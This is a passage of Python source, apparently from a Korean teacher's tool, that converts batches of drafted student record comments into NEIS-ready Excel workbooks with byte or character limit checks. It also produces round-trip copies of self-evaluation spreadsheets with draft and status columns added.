            out.append(s)
    return out


def draft_export_rows(batch) -> list[dict]:
    """일괄 초안 → 내보내기 공용 행 {name, text, revised, error} (초안을 revised 자리에)."""
    rows: list[dict] = []
    for b in batch or []:
        if not isinstance(b, dict):
            continue
        draft = str(b.get("draft") or "")
        rows.append(
            {
                "name": str(b.get("name") or ""),
                "text": draft,
                "revised": draft,
                "error": str(b.get("error") or ""),
            }
        )
    return rows


NEIS_SHEET = "나이스 입력"
_NEIS_COLS = ["이름", "내용", "글자 수", "NEIS 바이트", "제한 초과"]


def build_draft_neis_workbook(batch, neis_limit: int = 0, use_bytes: bool = True) -> bytes:
    """일괄 초안 → 나이스 입력용 엑셀(수식 무력화). 실패 항목 제외.

    use_bytes면 core.formatting.build_neis_workbook(바이트 한도 = 제한×3) 그대로,
    글자 수 기준이면 같은 열 구성으로 '제한 초과'만 글자 수로 판정한다.
    """
    from core.formatting import build_neis_workbook, safe_xlsx_bytes
    from core.rules import neis_bytes

    rows = draft_export_rows(batch)
    lim = int(neis_limit or 0)
    if use_bytes or not lim:
        return build_neis_workbook(rows, lim)
    import pandas as pd

    recs = []
    for r in rows:
        if r["error"]:
            continue
        c = r["revised"]
        recs.append(
            {
                "이름": r["name"],
                "내용": c,
                "글자 수": len(c),
                "NEIS 바이트": neis_bytes(c),
                "제한 초과": "초과" if len(c) > lim else "이내",
            }
        )
    return safe_xlsx_bytes(pd.DataFrame(recs, columns=_NEIS_COLS), NEIS_SHEET)


DRAFT_ROUNDTRIP_LABEL = "세특 초안"


def build_eval_roundtrip(df, batch, name_col, content_cols, notes_col=None):
    """엑셀 자기평가서 원본 오른쪽에 초안 / NEIS 바이트 / 상태 열을 붙인 사본.

    행 순서·빈 행·다른 열은 그대로 둔다. 행↔초안 대응은 parse_eval_table_with_notes와 같은
    규칙(이름·내용 기준 포함 여부, 중복 이름 순번)을 core.formatting.build_roster_roundtrip에 맡긴다.
    내보낼 때는 safe_xlsx_bytes를 거친다.
    """
    from core.formatting import build_roster_roundtrip
    from core.parsing import eval_row_source

    tmp = df.copy()
    src = "__lp_src__"
    while src in tmp.columns:
        src += "_"
    tmp[src] = [eval_row_source(row, content_cols, notes_col) for _, row in tmp.iterrows()]
    out = build_roster_roundtrip(tmp, draft_export_rows(batch), src, name_col)
    out = out.drop(columns=[src])
    added = list(out.columns[-3:])
    label = DRAFT_ROUNDTRIP_LABEL
    while label in out.columns and label != added[0]:
        label += " (생성)"
    out = out.rename(columns={added[0]: label})
    status = added[2]
    out[status] = [
        "초안 생성" if v in ("수정됨", "변경 없음") else v for v in out[status].tolist()
    ]
    return out
